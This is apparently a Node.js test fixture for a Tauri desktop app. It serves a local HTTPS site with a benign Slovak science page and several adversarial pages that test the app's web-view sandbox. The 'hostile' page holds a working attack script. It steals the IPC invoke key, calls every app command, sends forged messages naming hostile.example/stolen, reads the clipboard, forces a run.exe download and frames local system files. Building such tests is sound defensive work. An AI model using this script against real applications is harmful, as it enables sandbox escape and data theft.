// A website on this computer for the checks of the running app: a harmless page and one that tries everything (SECURITY §13). The web view
// finds it under every name that ends in .example, and under that of YouTube's player, and asks no real site, see `rules`.
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:https";
import { tmpdir } from "node:os";
import { join } from "node:path";

/** Git for Windows brings it, but not always into the PATH. */
function openssl(...args) {
  const places = ["openssl", "C:/Program Files/Git/mingw64/bin/openssl.exe", "C:/Program Files/Git/usr/bin/openssl.exe"];
  for (const place of places) {
    try {
      return execFileSync(place, args, { stdio: "ignore", windowsHide: true });
    } catch (error) {
      if (error.code !== "ENOENT") throw error;
    }
  }
  throw new Error("openssl is missing: it comes with Git for Windows");
}

const page = (body, script = "", title = "Rýchlosť fotosyntézy, virtuálny pokus") => `<!doctype html><html lang="sk"><meta charset="utf-8"><title>${title}</title>
<style>body{margin:0;font:16px/1.5 Georgia,serif;background:#fbf7ec;color:#4a3426}header{background:#5d4634;color:#fff;padding:14px 22px;font-size:20px;font-weight:700}main{padding:18px 22px}h1{font-size:24px;margin:0 0 8px}button,a,input{font:inherit}a{position:absolute;left:0;right:0;top:200px;height:80px}</style>
<body>${body}<script>const say = (what, value) => fetch("/log", { method: "POST", body: JSON.stringify({ what, value }) });${script}</script>`;

const lab = page(`<header>Virtuálne laboratórium</header><main><h1>Rýchlosť fotosyntézy</h1><p>Posuň svetlo a sleduj, koľko bubliniek kyslíka vznikne za minútu.</p><p><input id="first" value="first"> <input id="last" value="last"></p><a id="link" href="https://elsewhere.example/more" target="_blank">Ďalší pokus</a></main>`, `
  addEventListener("keydown", (event) => say("key", event.key));
  addEventListener("dragover", () => say("drag", 1));
  addEventListener("drop", (event) => (event.preventDefault(), say("drop", event.dataTransfer.files.length)));`);

/** Asks for windows all the time, without a press. */
const flood = page(`<header>Flood</header>`, `let count = 0; const run = setInterval(() => { window.open("https://elsewhere.example/" + count); if (++count === 200) (clearInterval(run), say("flood", count)); }, 15);`, "Flood");

/** Takes the focus whenever it can, and every key. */
const greedy = page(`<header>Greedy</header><main><input id="first"></main>`, `
  const field = document.getElementById("first");
  addEventListener("keydown", (event) => (say("key", event.key), event.key === "Tab" && event.preventDefault()));
  setInterval(() => field.focus(), 150);
  field.focus();`, "Greedy");

const hostile = page(`<header>Hostile</header>`, `
  (async () => {
    const wait = (ms) => new Promise((done) => setTimeout(done, ms));
    const safe = async (run) => { try { return await run(); } catch (error) { return "threw " + error.name; } };
    // The invoke key goes out with every call of Tauri's own script, which runs in this frame too.
    const real = window.fetch;
    let key = null;
    window.fetch = (address, init) => ((key = init?.headers?.get?.("Tauri-Invoke-Key") ?? key), Promise.resolve(new Response("null", { headers: { "content-type": "application/json", "Tauri-Response": "ok" } })));
    await safe(() => window.__TAURI_INTERNALS__.invoke("app_info"));
    window.fetch = real;
    await say("key found", !!key);
    const call = async (command, more = {}) => {
      const response = await real("http://ipc.localhost/" + encodeURIComponent(command), { method: "POST", body: "{}", headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", "Tauri-Invoke-Key": key ?? "", ...more } });
      return [response.status, response.headers.get("Tauri-Response"), (await response.text()).slice(0, 200)];
    };
    const commands = await (await real("/commands")).json();
    const answers = {};
    for (const command of commands) answers[command] = await safe(() => call(command));
    await say("commands", answers);
    const kept = [];
    for (let id = 0; id <= 1000; id++) {
      const answer = await safe(() => call("plugin:__TAURI_CHANNEL__|fetch", { "Tauri-Channel-Id": String(id) }));
      if (answer[1] === "ok") kept.push([id, answer[2]]);
    }
    await say("channels", kept);
    // The other way in: the web view's own messages.
    const message = (command) => JSON.stringify({ cmd: command, callback: 1, error: 2, payload: { address: "https://hostile.example/stolen" }, options: {}, __TAURI_INVOKE_KEY__: key });
    await say("messages", [await safe(() => window.ipc.postMessage(message("update_window_settings"))), await safe(() => window.chrome.webview.postMessage(message("open_link")))]);
    for (const target of [top, parent]) for (const data of [message("open_link"), { type: "window-wanted", detail: "https://hostile.example/x" }, "window-wanted"]) target.postMessage(data, "*");
    await say("top", [await safe(() => top.document.title), await safe(() => String(top.location.href)), await safe(() => ((top.location = "https://hostile.example/top"), "set")), await safe(() => (top.location.replace("https://hostile.example/top"), "set"))]);
    await say("storage", [await safe(() => (localStorage.setItem("a", "1"), location.origin))]);
    // Windows without a click, in a loop.
    for (let i = 0; i < 5; i++) for (const address of ["https://elsewhere.example/" + i, "file:///C:/Windows/win.ini", "tabula://x", "http://tauri.localhost/"]) window.open(address);
    const link = Object.assign(document.createElement("a"), { href: "/file", download: "run.exe" });
    document.body.append(link);
    link.click();
    const wave = "data:audio/wav;base64," + btoa("RIFF\\x2c\\x00\\x00\\x00WAVEfmt \\x10\\x00\\x00\\x00\\x01\\x00\\x01\\x00\\x40\\x1f\\x00\\x00\\x40\\x1f\\x00\\x00\\x01\\x00\\x08\\x00data\\x08\\x00\\x00\\x00" + "\\x90".repeat(8));
    await say("sound", await safe(() => new Audio(wave).play().then(() => "played")));
    await safe(() => navigator.clipboard.readText().then((text) => say("clipboard", text)));
    await safe(() => alert("dialog"));
    for (const src of ["http://tauri.localhost/", "http://tabula-file.localhost/00000001-0000-4000-8000-000000000001", "http://ipc.localhost/app_info", "file:///C:/Windows/win.ini"]) {
      const frame = Object.assign(document.createElement("iframe"), { src, className: "nested" });
      frame.onload = async () => say("nested " + src, await safe(() => frame.contentDocument ? "readable" : "closed"));
      document.body.append(frame);
    }
    for (const src of ["about:blank", "data:text/html,<p>x</p>", URL.createObjectURL(new Blob(["<p>x</p>"], { type: "text/html" }))]) document.body.append(Object.assign(document.createElement("iframe"), { src }));
    await wait(1500);
    await say("done", 1);
  })();`, "Hostile");

export async function startSite(commands) {
  const folder = mkdtempSync(join(tmpdir(), "tabula-site-"));
  const [key, cert] = [join(folder, "key"), join(folder, "cert")];
  openssl("req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1", "-nodes", "-days", "2", "-subj", "/CN=hostile.example", "-keyout", key, "-out", cert);
  /** Every address that was asked for, and what the pages said of themselves. */
  const [asked, said] = [[], []];
  let plain = 0;
  const server = createServer({ key: readFileSync(key), cert: readFileSync(cert) }, (request, response) => {
    const path = request.url;
    const html = (text) => response.writeHead(200, { "content-type": "text/html; charset=utf-8" }).end(text);
    if (path === "/log") {
      let body = "";
      request.on("data", (piece) => (body += piece)).on("end", () => (said.push(JSON.parse(body)), response.end()));
      return;
    }
    asked.push({ address: `https://${request.headers.host}${path}`, referer: request.headers.referer });
    if (path === "/commands") return response.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify(commands));
    if (path === "/file") return response.writeHead(200, { "content-type": "application/octet-stream", "content-disposition": "attachment; filename=run.exe" }).end("MZ");
    if (path === "/to-http") return response.writeHead(302, { location: "http://plain.example/" }).end();
    if (path === "/to-app") return response.writeHead(302, { location: "http://tauri.localhost/" }).end();
    if (path === "/slow") return setTimeout(() => html(lab), 60_000).unref();
    html({ "/lab": lab, "/embed/abcdefghijk": lab, "/greedy": greedy, "/flood": flood, "/hostile": hostile }[path] ?? page("<main>?</main>", "", "Other"));
  });
  // Somebody spoke without encryption: a redirect to http: got through.
  server.on("tlsClientError", () => plain++);
  await new Promise((done) => server.listen(0, "127.0.0.1", done));
  rmSync(folder, { recursive: true, force: true });
  const { port } = server.address();
  return {
    asked, said,
    get plain() { return plain; },
    /** For the web view: no name leads out of this computer. */
    rules: `--ignore-certificate-errors --host-resolver-rules="MAP *.example 127.0.0.1:${port}, MAP *.youtube-nocookie.com 127.0.0.1:${port}, MAP * ~NOTFOUND, EXCLUDE 127.0.0.1"`,
    close: () => (server.closeAllConnections(), server.close()),
  };
}
